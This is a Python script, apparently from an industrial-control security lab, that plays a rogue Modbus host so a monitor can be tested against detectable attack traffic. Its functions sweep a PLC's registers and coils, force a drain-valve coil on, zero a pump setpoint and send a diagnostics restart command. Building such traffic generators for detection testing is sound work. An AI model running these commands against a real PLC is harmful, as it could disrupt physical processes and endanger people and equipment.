"""Rogue host used ONLY against this local lab to generate detectable traffic.

Scenarios (each maps to something the monitor should catch later):
  recon           - sweep many registers/coils      -> new device + scanning
  write-coil      - Write Single Coil (FC 5)        -> unauthorized control cmd
  write-register  - Write Single Register (FC 6)    -> setpoint tampering
  diagnostic      - Diagnostics (FC 8)              -> restart/diagnostic abuse
"""
import argparse
import os

from pymodbus.client import ModbusTcpClient

PLC_HOST = os.getenv("PLC_HOST", "plc")


def recon(c):
    for start in range(0, 100, 10):
        c.read_holding_registers(start, 10, slave=1)
        c.read_coils(start, 10, slave=1)
    print("recon sweep done (addresses 0-99)")


def write_coil(c):
    c.write_coil(1, True, slave=1)               # open the drain valve
    print("wrote coil 1 = ON (drain valve open)")


def write_register(c):
    c.write_register(1, 0, slave=1)              # setpoint -> 0, pump stops
    print("wrote holding register 1 = 0 (setpoint tampered)")


def diagnostic(c):
    c.diag_restart_communication(True, slave=1)  # FC 8 / sub-function 1
    print("sent Diagnostics: Restart Communications Option")


SCENARIOS = {"recon": recon, "write-coil": write_coil,
             "write-register": write_register, "diagnostic": diagnostic}


def main():
    p = argparse.ArgumentParser(description=__doc__,
                                formatter_class=argparse.RawTextHelpFormatter)
    p.add_argument("scenario", choices=SCENARIOS)
    args = p.parse_args()
    client = ModbusTcpClient(PLC_HOST, port=502, timeout=3)
    if not client.connect():
        raise SystemExit("could not reach PLC")
    try:
        SCENARIOS[args.scenario](client)
    finally:
        client.close()


if __name__ == "__main__":
    main()
